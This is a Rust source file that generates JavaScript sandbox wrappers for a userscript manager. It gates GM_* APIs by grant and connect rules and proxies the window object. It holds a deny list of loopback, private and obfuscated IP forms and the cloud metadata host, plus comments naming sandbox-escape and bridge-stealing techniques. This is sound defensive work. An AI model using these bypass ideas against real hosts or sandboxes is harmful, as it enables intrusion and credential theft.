/// Host-only bootstrap script that MUST execute in a fresh Chromium/VM isolated realm
/// before any untrusted page script or userscript runs. Captures frozen JS intrinsics into
/// a non-configurable, non-writable slot consumed by [`generate_isolated_wrapper_js`].
///
/// NOTE: True cross-script prototype isolation and `unsafeWindow` containment require the
/// embedding browser host to execute each userscript in a dedicated isolated world / VM realm.
pub fn generate_bootstrap_intrinsics_js() -> &'static str {
    r#"/* Singularity Pre-Script Frozen Intrinsics Bootstrap (host-only) */
(function() {
  "use strict";
  const g = typeof window !== "undefined" ? window : globalThis;
  const SLOT = "__singularityFrozenIntrinsics";
  if (!g || Object.getOwnPropertyDescriptor(g, SLOT)) return;
  const freeze = Object.freeze;
  const fnCall = Function.prototype.call;
  const fnBind = Function.prototype.bind;
  const uncurry = (fn) => fnBind.call(fnCall, fn);
  const getOwnPropDesc = Object.getOwnPropertyDescriptor;
  const URLCtor = typeof URL === "function" ? URL : null;
  const urlGetter = (prop) => {
    if (!URLCtor || !URLCtor.prototype) return null;
    const d = getOwnPropDesc(URLCtor.prototype, prop);
    return (d && typeof d.get === "function") ? uncurry(d.get) : null;
  };
  const intrinsics = freeze({
    freeze,
    defineProperty: Object.defineProperty,
    objectAssign: Object.assign,
    objectCreate: Object.create,
    objectKeys: Object.keys,
    getOwnPropDesc,
    StringCtor: String,
    NumberCtor: Number,
    ErrorCtor: Error,
    fnCall,
    fnBind,
    hasOwn: uncurry(Object.prototype.hasOwnProperty),
    arrayIncludes: uncurry(Array.prototype.includes),
    arraySome: uncurry(Array.prototype.some),
    strToLowerCase: uncurry(String.prototype.toLowerCase),
    strEndsWith: uncurry(String.prototype.endsWith),
    strStartsWith: uncurry(String.prototype.startsWith),
    strTrim: uncurry(String.prototype.trim),
    strSlice: uncurry(String.prototype.slice),
    strIndexOf: uncurry(String.prototype.indexOf),
    strSplit: uncurry(String.prototype.split),
    strCharCodeAt: uncurry(String.prototype.charCodeAt),
    URLCtor,
    urlProtocol: urlGetter("protocol"),
    urlHostname: urlGetter("hostname"),
    urlOrigin: urlGetter("origin"),
    urlHref: urlGetter("href"),
    jsonParse: JSON.parse,
    jsonStringify: JSON.stringify,
    PromiseCtor: Promise,
    promiseResolveRaw: Promise.resolve,
    promiseThen: uncurry(Promise.prototype.then),
    promiseCatch: uncurry(Promise.prototype.catch),
    reflectGet: typeof Reflect === "object" && Reflect ? Reflect.get : null,
    reflectHas: typeof Reflect === "object" && Reflect ? Reflect.has : null,
    ProxyCtor: typeof Proxy === "function" ? Proxy : null,
  });
  Object.defineProperty(g, SLOT, {
    value: intrinsics,
    writable: false,
    enumerable: false,
    configurable: false,
  });
})();
"#
}

/// Generates an isolated-world IIFE JavaScript wrapper that exposes the requested
/// `GM_*` and Promise-based `GM.*` APIs strictly gated by `@grant` and `@connect`.
///
/// For full protection against cross-script prototype poisoning and `Function("return this")()`
/// escapes, the embedding browser host MUST run each userscript inside a genuine isolated
/// world / VM realm and evaluate [`generate_bootstrap_intrinsics_js`] prior to untrusted code.
/// Host-side `GM_xmlhttpRequest` handlers MUST also re-validate resolved DNS IPs and redirects.
pub fn generate_isolated_wrapper_js(record: &UserScriptRecord) -> String {
    let kv_raw = serde_json::to_string(&record.kv_storage).unwrap_or_else(|_| "{}".into());
    let kv_json = escape_json_for_js_embed(&kv_raw);
    let grants_raw = serde_json::to_string(&record.meta.grants).unwrap_or_else(|_| "[]".into());
    let grants_json = escape_json_for_js_embed(&grants_raw);
    let mut allowed_hosts: Vec<&str> = Vec::with_capacity(
        record.meta.connects.len() + record.granted_connect_hosts.len(),
    );
    for h in &record.meta.connects {
        allowed_hosts.push(h.as_str());
    }
    for h in &record.granted_connect_hosts {
        if !allowed_hosts.contains(&h.as_str()) {
            allowed_hosts.push(h.as_str());
        }
    }
    let connects_raw = serde_json::to_string(&allowed_hosts).unwrap_or_else(|_| "[]".into());
    let connects_json = escape_json_for_js_embed(&connects_raw);
    let gm_info_raw = serde_json::json!({
        "scriptHandler": "Singularity",
        "version": env!("CARGO_PKG_VERSION"),
        "scriptMetaStr": record.meta.raw_meta_block,
        "script": {
            "id": record.id,
            "name": record.meta.name,
            "namespace": record.meta.namespace,
            "version": record.meta.version,
            "description": record.meta.description,
            "author": record.meta.author,
            "matches": record.meta.matches,
            "includes": record.meta.includes,
            "excludes": record.meta.excludes,
            "grants": record.meta.grants,
            "run-at": record.meta.run_at.as_str(),
        }
    })
    .to_string();
    let gm_info_json = escape_json_for_js_embed(&gm_info_raw);
    let script_id_raw = serde_json::to_string(&record.id).unwrap_or_else(|_| "\"\"".into());
    let script_id_json = escape_json_for_js_embed(&script_id_raw);
    let source_raw = serde_json::to_string(&record.source).unwrap_or_else(|_| "\"\"".into());
    let source_json = escape_json_for_js_embed(&source_raw);

    format!(
        r#"/* Singularity Isolated-World Userscript Runtime */
(function() {{
  "use strict";
  const __run = (function() {{
    const __SCRIPT_ID__ = {script_id_json};
    const __RAW_WINDOW__ = typeof window !== "undefined" ? window : undefined;
    const __PRE__ = (__RAW_WINDOW__ && __RAW_WINDOW__.__singularityFrozenIntrinsics) || null;
    const __freeze = __PRE__ ? __PRE__.freeze : Object.freeze;
    const __defineProperty = __PRE__ ? __PRE__.defineProperty : Object.defineProperty;
    const __objectAssign = __PRE__ ? __PRE__.objectAssign : Object.assign;
    const __objectCreate = __PRE__ ? __PRE__.objectCreate : Object.create;
    const __objectKeys = __PRE__ ? __PRE__.objectKeys : Object.keys;
    const __getOwnPropDesc = __PRE__ ? __PRE__.getOwnPropDesc : Object.getOwnPropertyDescriptor;
    const __String__ = __PRE__ ? __PRE__.StringCtor : String;
    const __Number__ = __PRE__ ? __PRE__.NumberCtor : Number;
    const __Error__ = __PRE__ ? __PRE__.ErrorCtor : Error;
    const __fnCall = __PRE__ ? __PRE__.fnCall : Function.prototype.call;
    const __fnBind = __PRE__ ? __PRE__.fnBind : Function.prototype.bind;
    const __uncurry = (fn) => __fnCall.call(__fnBind, __fnCall, fn);
    const __hasOwn = __PRE__ ? __PRE__.hasOwn : __uncurry(Object.prototype.hasOwnProperty);
    const __arrayIncludes = __PRE__ ? __PRE__.arrayIncludes : __uncurry(Array.prototype.includes);
    const __arraySome = __PRE__ ? __PRE__.arraySome : __uncurry(Array.prototype.some);
    const __strToLowerCase = __PRE__ ? __PRE__.strToLowerCase : __uncurry(String.prototype.toLowerCase);
    const __strEndsWith = __PRE__ ? __PRE__.strEndsWith : __uncurry(String.prototype.endsWith);
    const __strStartsWith = __PRE__ ? __PRE__.strStartsWith : __uncurry(String.prototype.startsWith);
    const __strTrim = __PRE__ ? __PRE__.strTrim : __uncurry(String.prototype.trim);
    const __strSlice = __PRE__ ? __PRE__.strSlice : __uncurry(String.prototype.slice);
    const __strIndexOf = __PRE__ ? __PRE__.strIndexOf : __uncurry(String.prototype.indexOf);
    const __strSplit = __PRE__ ? __PRE__.strSplit : __uncurry(String.prototype.split);
    const __strCharCodeAt = __PRE__ ? __PRE__.strCharCodeAt : __uncurry(String.prototype.charCodeAt);
    const __URL__ = typeof URL === "function" ? URL : null;
    const __effURL__ = __PRE__ ? __PRE__.URLCtor : __URL__;
    const __urlGetter = (prop) => {{
      if (__PRE__) {{
        if (prop === "protocol") return __PRE__.urlProtocol;
        if (prop === "hostname") return __PRE__.urlHostname;
        if (prop === "origin") return __PRE__.urlOrigin;
        if (prop === "href") return __PRE__.urlHref;
      }}
      if (!__URL__ || !__URL__.prototype) return null;
      const desc = __getOwnPropDesc(__URL__.prototype, prop);
      return (desc && typeof desc.get === "function") ? __uncurry(desc.get) : null;
    }};
    const __urlProtocol = __urlGetter("protocol");
    const __urlHostname = __urlGetter("hostname");
    const __urlOrigin = __urlGetter("origin");
    const __urlHref = __urlGetter("href");
    const __jsonParse = __PRE__ ? __PRE__.jsonParse : JSON.parse;
    const __jsonStringify = __PRE__ ? __PRE__.jsonStringify : JSON.stringify;
    const __Promise__ = __PRE__ ? __PRE__.PromiseCtor : Promise;
    const __promiseResolveRaw = __PRE__ ? __PRE__.promiseResolveRaw : Promise.resolve;
    const __promiseResolve = (val) => __fnCall.call(__fnCall, __promiseResolveRaw, __Promise__, val);
    const __promiseThen = __PRE__ ? __PRE__.promiseThen : __uncurry(Promise.prototype.then);
    const __promiseCatch = __PRE__ ? __PRE__.promiseCatch : __uncurry(Promise.prototype.catch);
    const __Proxy__ = __PRE__ ? __PRE__.ProxyCtor : (typeof Proxy === "function" ? Proxy : null);
    const __parseInt__ = __Number__.parseInt;
    const __isNaN__ = __Number__.isNaN;

    function __deepFreeze(obj) {{
      if (obj && typeof obj === "object") {{
        __freeze(obj);
        const keys = __objectKeys(obj);
        for (let i = 0; i < keys.length; i += 1) {{
          __deepFreeze(obj[keys[i]]);
        }}
      }}
      return obj;
    }}

    const __GRANTS__ = __freeze({grants_json});
    const __CONNECT_ALLOW__ = __freeze({connects_json});
    const __KV__ = __objectAssign(__objectCreate(null), {kv_json});
    const __BRIDGE_DESC__ = __RAW_WINDOW__
      ? __getOwnPropDesc(__RAW_WINDOW__, "__singularityUserscriptBridge")
      : null;
    const __BRIDGE__ = (__BRIDGE_DESC__ && !__BRIDGE_DESC__.get && !__BRIDGE_DESC__.set)
      ? (__BRIDGE_DESC__.value || null)
      : null;
    const __BRIDGE_INVOKE_RAW__ = (() => {{
      if (!__BRIDGE__) return null;
      const d = __getOwnPropDesc(__BRIDGE__, "invoke");
      const fn = (d && !d.get && !d.set) ? d.value : __BRIDGE__.invoke;
      return typeof fn === "function" ? fn : null;
    }})();
    const __BRIDGE_INVOKE__ = __BRIDGE_INVOKE_RAW__
      ? __fnCall.call(__fnBind, __BRIDGE_INVOKE_RAW__, __BRIDGE__)
      : null;
    const __BRIDGE_MENU_RAW__ = (() => {{
      if (!__BRIDGE__) return null;
      const d = __getOwnPropDesc(__BRIDGE__, "bindMenuCallback");
      const fn = (d && !d.get && !d.set) ? d.value : __BRIDGE__.bindMenuCallback;
      return typeof fn === "function" ? fn : null;
    }})();
    const __BRIDGE_BIND_MENU__ = __BRIDGE_MENU_RAW__
      ? __fnCall.call(__fnBind, __BRIDGE_MENU_RAW__, __BRIDGE__)
      : null;

    // Clear and permanently lock the privileged bridge slot as a non-configurable,
    // non-enumerable, writable data property holding `undefined`. This allows the host to
    // re-assign `window.__singularityUserscriptBridge = nextBridge` before each subsequent
    // userscript on the same page while preventing any earlier userscript from calling
    // `Object.defineProperty(realGlobal, "__singularityUserscriptBridge", {{ set(...) }})`
    // to steal the next script's bridge.
    if (__RAW_WINDOW__) {{
      try {{
        delete __RAW_WINDOW__.__singularityUserscriptBridge;
      }} catch (_) {{}}
      try {{
        __defineProperty(__RAW_WINDOW__, "__singularityUserscriptBridge", {{
          value: undefined,
          writable: true,
          enumerable: false,
          configurable: false,
        }});
      }} catch (_) {{
        try {{
          __RAW_WINDOW__.__singularityUserscriptBridge = undefined;
        }} catch (_) {{}}
      }}
    }}

    function __hasGrant(name) {{
      return __arrayIncludes(__GRANTS__, name);
    }}

    function __assertGrant(syncName, asyncName) {{
      if (!__hasGrant(syncName) && !__hasGrant(asyncName)) {{
        throw new __Error__("[Singularity Userscript] Missing @grant for " + syncName);
      }}
    }}

    function __postBridge(action, payload) {{
      if (__BRIDGE_INVOKE__) {{
        return __BRIDGE_INVOKE__(__SCRIPT_ID__, action, payload);
      }}
      return __promiseResolve(null);
    }}

    function __isNonGlobalIpv4Octets(a, b, c, d) {{
      return (
        a === 0 ||
        a === 10 ||
        a === 127 ||
        a >= 224 ||
        (a === 100 && b >= 64 && b <= 127) ||
        (a === 169 && b === 254) ||
        (a === 172 && b >= 16 && b <= 31) ||
        (a === 192 && b === 168) ||
        (a === 192 && b === 0 && c === 0) ||
        (a === 198 && (b === 18 || b === 19)) ||
        (a === 255 && b === 255 && c === 255 && d === 255)
      );
    }}

    function __parseFlexibleIpv4ToOctets(s) {{
      const parts = __strSplit(s, ".");
      if (parts.length === 0 || parts.length > 4) return null;
      const vals = [];
      for (let i = 0; i < parts.length; i += 1) {{
        const p = parts[i];
        if (!p) return null;
        let v = NaN;
        if (__strStartsWith(p, "0x")) {{
          if (p.length < 3) return null;
          for (let j = 2; j < p.length; j += 1) {{
            const ch = __strCharCodeAt(p, j);
            if (!((ch >= 48 && ch <= 57) || (ch >= 97 && ch <= 102))) return null;
          }}
          v = __parseInt__(p, 16);
        }} else if (__strStartsWith(p, "0") && p.length > 1) {{
          for (let j = 0; j < p.length; j += 1) {{
            const ch = __strCharCodeAt(p, j);
            if (ch < 48 || ch > 55) return null;
          }}
          v = __parseInt__(p, 8);
        }} else {{
          for (let j = 0; j < p.length; j += 1) {{
            const ch = __strCharCodeAt(p, j);
            if (ch < 48 || ch > 57) return null;
          }}
          v = __parseInt__(p, 10);
        }}
        if (__isNaN__(v) || v < 0) return null;
        vals[i] = v;
      }}
      let addr = -1;
      if (vals.length === 1 && vals[0] <= 0xffffffff) addr = vals[0] >>> 0;
      else if (vals.length === 2 && vals[0] <= 0xff && vals[1] <= 0xffffff) addr = ((vals[0] << 24) | vals[1]) >>> 0;
      else if (vals.length === 3 && vals[0] <= 0xff && vals[1] <= 0xff && vals[2] <= 0xffff) addr = ((vals[0] << 24) | (vals[1] << 16) | vals[2]) >>> 0;
      else if (vals.length === 4 && vals[0] <= 0xff && vals[1] <= 0xff && vals[2] <= 0xff && vals[3] <= 0xff) addr = ((vals[0] << 24) | (vals[1] << 16) | (vals[2] << 8) | vals[3]) >>> 0;
      else return null;
      return [(addr >>> 24) & 0xff, (addr >>> 16) & 0xff, (addr >>> 8) & 0xff, addr & 0xff];
    }}

    function __parseIpv6Segments(s) {{
      if (__strIndexOf(s, "::") !== -1) {{
        const halves = __strSplit(s, "::");
        if (halves.length !== 2) return null;
        const left = halves[0] ? __strSplit(halves[0], ":") : [];
        const right = halves[1] ? __strSplit(halves[1], ":") : [];
        const lastIdx = right.length - 1;
        let tail = [];
        if (lastIdx >= 0 && __strIndexOf(right[lastIdx], ".") !== -1) {{
          const oct = __parseFlexibleIpv4ToOctets(right[lastIdx]);
          if (!oct) return null;
          right.length = lastIdx;
          tail = [((oct[0] << 8) | oct[1]), ((oct[2] << 8) | oct[3])];
        }}
        const fill = 8 - left.length - right.length - tail.length;
        if (fill < 0) return null;
        const segs = [];
        let k = 0;
        for (let i = 0; i < left.length; i += 1) segs[k++] = __parseInt__(left[i], 16);
        for (let i = 0; i < fill; i += 1) segs[k++] = 0;
        for (let i = 0; i < right.length; i += 1) segs[k++] = __parseInt__(right[i], 16);
        for (let i = 0; i < tail.length; i += 1) segs[k++] = tail[i];
        return segs;
      }}
      const parts = __strSplit(s, ":");
      let tail = [];
      if (parts.length === 7 && __strIndexOf(parts[6], ".") !== -1) {{
        const oct = __parseFlexibleIpv4ToOctets(parts[6]);
        if (!oct) return null;
        parts.length = 6;
        tail = [((oct[0] << 8) | oct[1]), ((oct[2] << 8) | oct[3])];
      }}
      if (parts.length + tail.length !== 8) return null;
      const segs = [];
      let k = 0;
      for (let i = 0; i < parts.length; i += 1) segs[k++] = __parseInt__(parts[i], 16);
      for (let i = 0; i < tail.length; i += 1) segs[k++] = tail[i];
      return segs;
    }}

    function __isLoopbackHost(host) {{
      let bare = __String__(host || "");
      if (__strStartsWith(bare, "[")) bare = __strSlice(bare, 1);
      if (__strEndsWith(bare, "]")) bare = __strSlice(bare, 0, bare.length - 1);
      const pctIdx = __strIndexOf(bare, "%");
      if (pctIdx !== -1) bare = __strSlice(bare, 0, pctIdx);
      while (__strEndsWith(bare, ".")) {{
        bare = __strSlice(bare, 0, bare.length - 1);
      }}
      bare = __strToLowerCase(bare);
      if (
        bare === "" ||
        bare === "localhost" ||
        __strEndsWith(bare, ".localhost") ||
        __strEndsWith(bare, ".local") ||
        bare === "metadata.google.internal" ||
        bare === "::1" ||
        bare === "::"
      ) {{
        return true;
      }}
      const v4 = __parseFlexibleIpv4ToOctets(bare);
      if (v4) {{
        return __isNonGlobalIpv4Octets(v4[0], v4[1], v4[2], v4[3]);
      }}
      if (__strIndexOf(bare, ":") !== -1) {{
        const s = __parseIpv6Segments(bare);
        if (!s || s.length !== 8) return true;
        for (let i = 0; i < 8; i += 1) {{
          if (__isNaN__(s[i]) || s[i] < 0 || s[i] > 0xffff) return true;
        }}
        if (s[0] === 0 && s[1] === 0 && s[2] === 0 && s[3] === 0 && s[4] === 0 && s[5] === 0) return true;
        if (s[0] === 0 && s[1] === 0 && s[2] === 0 && s[3] === 0 && s[4] === 0 && s[5] === 0xffff) {{
          return __isNonGlobalIpv4Octets((s[6] >>> 8) & 0xff, s[6] & 0xff, (s[7] >>> 8) & 0xff, s[7] & 0xff);
        }}
        if ((s[0] & 0xfe00) === 0xfc00 || (s[0] & 0xffc0) === 0xfe80 || (s[0] & 0xffc0) === 0xfec0 || (s[0] & 0xff00) === 0xff00) return true;
        if (s[0] === 0x0064 && s[1] === 0xff9b && ((s[2] === 0 && s[3] === 0 && s[4] === 0 && s[5] === 0) || s[2] === 0x0001)) return true;
        if (s[0] === 0x0100 && s[1] === 0 && s[2] === 0 && s[3] === 0) return true;
        if (s[0] === 0x2001 && s[1] === 0) return true;
        if (s[0] === 0x2002) {{
          return __isNonGlobalIpv4Octets((s[1] >>> 8) & 0xff, s[1] & 0xff, (s[2] >>> 8) & 0xff, s[2] & 0xff);
        }}
      }}
      return false;
    }}

    function __resolveAllowedUrl(targetUrl) {{
      try {{
        if (!__effURL__ || !__urlProtocol || !__urlHostname || !__urlOrigin || !__urlHref) {{
          return null;
        }}
        const baseHref = (__RAW_WINDOW__ && __RAW_WINDOW__.location && __RAW_WINDOW__.location.href) || "about:blank";
        const parsed = new __effURL__(targetUrl, baseHref);
        const protocol = __urlProtocol(parsed);
        if (protocol !== "http:" && protocol !== "https:") {{
          return null;
        }}
        const host = __strToLowerCase(__urlHostname(parsed));
        if (__isLoopbackHost(host)) {{
          return null;
        }}
        const canonicalHref = __urlHref(parsed);
        if (__arrayIncludes(__CONNECT_ALLOW__, "*")) return canonicalHref;
        if (
          __arrayIncludes(__CONNECT_ALLOW__, "self")
          && __RAW_WINDOW__
          && __RAW_WINDOW__.location
          && __urlOrigin(parsed) === __RAW_WINDOW__.location.origin
        ) {{
          return canonicalHref;
        }}
        const allowed = __arraySome(__CONNECT_ALLOW__, (rule) => {{
          let r = __strToLowerCase(__strTrim(__String__(rule)));
          while (__strStartsWith(r, ".")) {{
            r = __strSlice(r, 1);
          }}
          return r.length > 0 && (host === r || __strEndsWith(host, "." + r));
        }});
        return allowed ? canonicalHref : null;
      }} catch (_) {{
        return null;
      }}
    }}

    function __isHostAllowed(targetUrl) {{
      return __resolveAllowedUrl(targetUrl) !== null;
    }}

    const GM_info = __deepFreeze({gm_info_json});

    function GM_getValue(key, defaultValue) {{
      __assertGrant("GM_getValue", "GM.getValue");
      const k = __String__(key);
      if (!__hasOwn(__KV__, k)) return defaultValue;
      try {{ return __jsonParse(__KV__[k]); }} catch (_) {{ return __KV__[k]; }}
    }}

    function GM_setValue(key, value) {{
      __assertGrant("GM_setValue", "GM.setValue");
      const k = __String__(key);
      const serialized = __jsonStringify(value);
      __KV__[k] = serialized;
      __postBridge("kv_set", {{ key: k, value: serialized }});
    }}

    function GM_deleteValue(key) {{
      __assertGrant("GM_deleteValue", "GM.deleteValue");
      const k = __String__(key);
      delete __KV__[k];
      __postBridge("kv_delete", {{ key: k }});
    }}

    function GM_listValues() {{
      __assertGrant("GM_listValues", "GM.listValues");
      return __objectKeys(__KV__);
    }}

    function GM_addStyle(css) {{
      __assertGrant("GM_addStyle", "GM.addStyle");
      const style = document.createElement("style");
      style.setAttribute("data-singularity-userscript", __SCRIPT_ID__);
      style.textContent = __String__(css || "");
      (document.head || document.documentElement).appendChild(style);
      return style;
    }}

    function GM_xmlhttpRequest(details) {{
      __assertGrant("GM_xmlhttpRequest", "GM.xmlHttpRequest");
      const rawUrl = details ? details.url : undefined;
      if (!details || typeof rawUrl !== "string") {{
        throw new __Error__("[Singularity Userscript] GM_xmlhttpRequest requires details.url");
      }}
      const validatedUrl = __resolveAllowedUrl(rawUrl);
      if (!validatedUrl) {{
        const err = new __Error__("[Singularity Userscript] Host blocked by @connect policy: " + rawUrl);
        if (typeof details.onerror === "function") details.onerror(err);
        return {{ abort() {{}} }};
      }}
      const reqPayload = __objectAssign(__objectCreate(null), details, {{ url: validatedUrl }});
      const __xhrP = __postBridge("xhr", reqPayload);
      const __xhrHandled = __promiseThen(
        __xhrP,
        (resp) => {{
          if (typeof details.onload === "function") details.onload(resp);
        }}
      );
      __promiseCatch(__xhrHandled, (err) => {{
        if (typeof details.onerror === "function") details.onerror(err);
      }});
      return {{ abort() {{ __postBridge("xhr_abort", {{ url: validatedUrl }}); }} }};
    }}

    function GM_registerMenuCommand(caption, callback, accessKey) {{
      __assertGrant("GM_registerMenuCommand", "GM.registerMenuCommand");
      const cmdId = __SCRIPT_ID__ + ":menu:" + __String__(caption);
      __postBridge("register_menu", {{ id: cmdId, caption: __String__(caption), accessKey: accessKey || null }});
      if (__BRIDGE_BIND_MENU__) {{
        __BRIDGE_BIND_MENU__(cmdId, callback);
      }}
      return cmdId;
    }}

    function GM_notification(textOrOpts, title, image, onclick) {{
      __assertGrant("GM_notification", "GM.notification");
      const opts = typeof textOrOpts === "object" && textOrOpts !== null
        ? textOrOpts
        : {{ text: __String__(textOrOpts || ""), title: title || GM_info.script.name, image: image || null }};
      __promiseThen(__postBridge("notification", opts), () => {{
        if (typeof onclick === "function") onclick();
        else if (typeof opts.onclick === "function") opts.onclick();
      }});
    }}

    function GM_setClipboard(data, info) {{
      __assertGrant("GM_setClipboard", "GM.setClipboard");
      __postBridge("clipboard_set", {{ data: __String__(data || ""), info: info || "text/plain" }});
    }}

    const gmAsync = __objectCreate(null);
    gmAsync.info = GM_info;
    if (__hasGrant("GM_getValue") || __hasGrant("GM.getValue")) {{
      gmAsync.getValue = (k, d) => __promiseResolve(GM_getValue(k, d));
    }}
    if (__hasGrant("GM_setValue") || __hasGrant("GM.setValue")) {{
      gmAsync.setValue = (k, v) => __promiseResolve(GM_setValue(k, v));
    }}
    if (__hasGrant("GM_deleteValue") || __hasGrant("GM.deleteValue")) {{
      gmAsync.deleteValue = (k) => __promiseResolve(GM_deleteValue(k));
    }}
    if (__hasGrant("GM_listValues") || __hasGrant("GM.listValues")) {{
      gmAsync.listValues = () => __promiseResolve(GM_listValues());
    }}
    if (__hasGrant("GM_addStyle") || __hasGrant("GM.addStyle")) {{
      gmAsync.addStyle = (css) => __promiseResolve(GM_addStyle(css));
    }}
    if (__hasGrant("GM_xmlhttpRequest") || __hasGrant("GM.xmlHttpRequest")) {{
      gmAsync.xmlHttpRequest = (details) => GM_xmlhttpRequest(details);
    }}
    if (__hasGrant("GM_registerMenuCommand") || __hasGrant("GM.registerMenuCommand")) {{
      gmAsync.registerMenuCommand = (c, cb, ak) => __promiseResolve(GM_registerMenuCommand(c, cb, ak));
    }}
    if (__hasGrant("GM_notification") || __hasGrant("GM.notification")) {{
      gmAsync.notification = (o, t, i, fn) => __promiseResolve(GM_notification(o, t, i, fn));
    }}
    if (__hasGrant("GM_setClipboard") || __hasGrant("GM.setClipboard")) {{
      gmAsync.setClipboard = (d, info) => __promiseResolve(GM_setClipboard(d, info));
    }}
    const GM = __freeze(gmAsync);

    const __hasUnsafeWindow = __hasGrant("unsafeWindow");
    const __sandboxGlobals = __objectCreate(null);
    // Strict allowlist when `@grant unsafeWindow` is absent so privileged host globals
    // (document, fetch, XMLHttpRequest, storage, bridge) are not forwarded via Proxy.
    // Note: genuine isolation from `Function("return this")()` requires a separate
    // Chromium isolated world / VM realm in the browser host.
    const __SAFE_SANDBOX_PROPS__ = __objectAssign(__objectCreate(null), {{
      console: true,
      setTimeout: true,
      clearTimeout: true,
      setInterval: true,
      clearInterval: true,
      requestAnimationFrame: true,
      cancelAnimationFrame: true,
      URL: true,
      URLSearchParams: true,
      Math: true,
      Date: true,
      JSON: true,
      RegExp: true,
      Map: true,
      Set: true,
      WeakMap: true,
      WeakSet: true,
      Promise: true,
      Error: true,
      TypeError: true,
      RangeError: true,
      Array: true,
      Object: true,
      String: true,
      Number: true,
      Boolean: true,
      Symbol: true,
      Uint8Array: true,
      TextEncoder: true,
      TextDecoder: true,
      atob: true,
      btoa: true,
      encodeURIComponent: true,
      decodeURIComponent: true,
    }});
    const __sandboxLocation__ = (() => {{
      const loc = __RAW_WINDOW__ && __RAW_WINDOW__.location;
      if (!loc) return undefined;
      return __freeze({{
        href: __String__(loc.href || ""),
        origin: __String__(loc.origin || ""),
        protocol: __String__(loc.protocol || ""),
        host: __String__(loc.host || ""),
        hostname: __String__(loc.hostname || ""),
        pathname: __String__(loc.pathname || ""),
        search: __String__(loc.search || ""),
        hash: __String__(loc.hash || ""),
      }});
    }})();
    const __sandboxWindow = (__RAW_WINDOW__ && __Proxy__)
      ? new __Proxy__(__sandboxGlobals, {{
          get(target, prop) {{
            if (prop === "__singularityUserscriptBridge" || prop === "__singularityFrozenIntrinsics") return undefined;
            if (
              prop === "window"
              || prop === "self"
              || prop === "globalThis"
              || prop === "top"
              || prop === "parent"
              || prop === "frames"
            ) {{
              return __sandboxWindow;
            }}
            if (prop === "opener") return undefined;
            if (prop === "location") return __sandboxLocation__;
            if (__hasOwn(target, prop)) return target[prop];
            if (typeof prop === "string" && __hasOwn(__SAFE_SANDBOX_PROPS__, prop)) {{
              const val = __RAW_WINDOW__[prop];
              return (typeof val === "function" && !("prototype" in val))
                ? __fnCall.call(__fnBind, val, __RAW_WINDOW__)
                : val;
            }}
            return undefined;
          }},
          set(target, prop, value) {{
            if (prop === "__singularityUserscriptBridge" || prop === "__singularityFrozenIntrinsics") return false;
            target[prop] = value;
            return true;
          }},
          has(target, prop) {{
            if (prop === "__singularityUserscriptBridge" || prop === "__singularityFrozenIntrinsics") return false;
            if (prop === "location") return __sandboxLocation__ !== undefined;
            return __hasOwn(target, prop) || (typeof prop === "string" && __hasOwn(__SAFE_SANDBOX_PROPS__, prop));
          }},
        }})
      : undefined;

    const __win = __hasUnsafeWindow ? __RAW_WINDOW__ : __sandboxWindow;
    const __fn = new Function(
      "GM", "GM_info", "GM_getValue", "GM_setValue", "GM_deleteValue",
      "GM_listValues", "GM_addStyle", "GM_xmlhttpRequest", "GM_registerMenuCommand",
      "GM_notification", "GM_setClipboard", "unsafeWindow",
      "window", "self", "globalThis", "top", "parent", "frames", "opener",
      "\"use strict\";\n" + {source_json}
    );
    return function() {{
      return __fn.call(
        __win,
        GM,
        GM_info,
        (__hasGrant("GM_getValue") || __hasGrant("GM.getValue")) ? GM_getValue : undefined,
        (__hasGrant("GM_setValue") || __hasGrant("GM.setValue")) ? GM_setValue : undefined,
        (__hasGrant("GM_deleteValue") || __hasGrant("GM.deleteValue")) ? GM_deleteValue : undefined,
        (__hasGrant("GM_listValues") || __hasGrant("GM.listValues")) ? GM_listValues : undefined,
        (__hasGrant("GM_addStyle") || __hasGrant("GM.addStyle")) ? GM_addStyle : undefined,
        (__hasGrant("GM_xmlhttpRequest") || __hasGrant("GM.xmlHttpRequest")) ? GM_xmlhttpRequest : undefined,
        (__hasGrant("GM_registerMenuCommand") || __hasGrant("GM.registerMenuCommand")) ? GM_registerMenuCommand : undefined,
        (__hasGrant("GM_notification") || __hasGrant("GM.notification")) ? GM_notification : undefined,
        (__hasGrant("GM_setClipboard") || __hasGrant("GM.setClipboard")) ? GM_setClipboard : undefined,
        __hasUnsafeWindow ? __RAW_WINDOW__ : undefined,
        __win,
        __win,
        __win,
        __win,
        __win,
        __win,
        undefined
      );
    }};
  }})();
  __run();
}})();
"#,
        script_id_json = script_id_json,
        grants_json = grants_json,
        connects_json = connects_json,
        kv_json = kv_json,
        gm_info_json = gm_info_json,
        source_json = source_json
    )
}

// ============================================================================
// 6. UserscriptManager (Disk Storage, KV Storage, JSON & ZIP Import/Export)
// ============================================================================

/// Installed userscript record including persistent `GM_getValue`/`GM_setValue` KV store.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct UserScriptRecord {
    pub id: String,
    pub meta: UserScriptMeta,
    pub source: String,
    pub enabled: bool,
    #[serde(default)]
    pub kv_storage: BTreeMap<String, String>,
    #[serde(default)]
    pub granted_connect_hosts: Vec<String>,
    pub installed_unix: u64,
    pub updated_unix: u64,
}

#[derive(Debug, Clone, Deserialize)]
struct UserscriptIndexEntry {
    id: String,
    meta: UserScriptMeta,
    enabled: bool,
    kv_storage: BTreeMap<String, String>,
    granted_connect_hosts: Vec<String>,
    installed_unix: u64,
    updated_unix: u64,
}

#[derive(Serialize)]
struct UserscriptIndexEntryRef<'a> {
    id: &'a str,
    meta: &'a UserScriptMeta,
    enabled: bool,
    kv_storage: &'a BTreeMap<String, String>,
    granted_connect_hosts: &'a [String],
    installed_unix: u64,
    updated_unix: u64,
}

#[derive(Debug, Clone, Deserialize)]
struct UserscriptExportBundle {
    format: String,
    scripts: Vec<UserScriptRecord>,
}

#[derive(Serialize)]
struct UserscriptExportBundleRefOwned {
    format: &'static str,
    exported_unix: u64,
    scripts: Vec<UserScriptRecord>,
}

const MAX_SOURCE_LRU_ENTRIES: usize = 32;
const MAX_SOURCE_LRU_BYTES: usize = 4 * 1024 * 1024;

#[derive(Debug, Default)]
struct SourceLruCache {
    entries: VecDeque<(String, Arc<str>)>,
    total_bytes: usize,
}

impl SourceLruCache {
    fn get(&mut self, id: &str) -> Option<Arc<str>> {
        let pos = self.entries.iter().position(|(k, _)| k == id)?;
        let entry = self.entries.remove(pos)?;
        let val = Arc::clone(&entry.1);
        self.entries.push_back(entry);
        Some(val)
    }

    fn insert(&mut self, id: &str, source: Arc<str>) {
